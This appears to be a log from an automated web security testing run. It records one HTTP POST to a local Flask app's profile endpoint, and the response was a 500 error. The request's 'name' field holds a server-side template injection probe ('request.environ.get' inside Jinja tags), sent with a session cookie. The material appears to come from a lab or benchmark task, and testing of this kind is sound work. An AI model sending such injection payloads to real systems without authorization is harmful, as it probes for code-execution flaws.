# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-1-5
- **Identifier**: test_environ_get_method_safe
- **Call ID**: 3ELEk6DmXsKvavpiuWEqB6Ig8mi

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfb8A.R1SVp_FcgsEnztVJ9otyI9hCMVQ'
https: auto
method: POST
post-params: name={% if request.environ.get('PATH_INFO') %}{{1}}{% endif %}&lastname=Doe&email=john@example.com&loan_amount=10000.0&loan_term_months=60&monthly_payment=212.47
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32789/profile
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32789/profile)
[info] request packet (514 bytes):
POST /profile HTTP/1.1
Host: 127.0.0.1:32789
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfb8A.R1SVp_FcgsEnztVJ9otyI9hCMVQ
Content-Type: application/x-www-form-urlencoded
Content-Length: 195

name=%7B%25+if+request.environ.get%28%27PATH_INFO%27%29+%25%7D%7B%7B1%7D%7D%7B%25+endif+%25%7D&lastname=Doe&email=john%40example.com&loan_amount=10000.0&loan_term_months=60&monthly_payment=212.47
[info] remote 127.0.0.1:32789 is open
[info] dns: 137ns, connect: 179.017µs, server: 13.592814ms, total: 25.103367ms
[info] response: HTTP/1.1 500 INTERNAL SERVER ERROR (body size: 265)
[info] request packet [size:514] saved to /home/djx/yakit-projects/temp/http-request-1743069604.txt
[info] response packet [size:536] saved to /home/djx/yakit-projects/temp/http-response-3494478448.txt
[info] response packet (536 bytes):
HTTP/1.1 500 INTERNAL SERVER ERROR
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Thu, 28 May 2026 06:26:29 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Length: 265

<!doctype html>
<html lang=en>
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>

``````````

## STDERR

(empty)
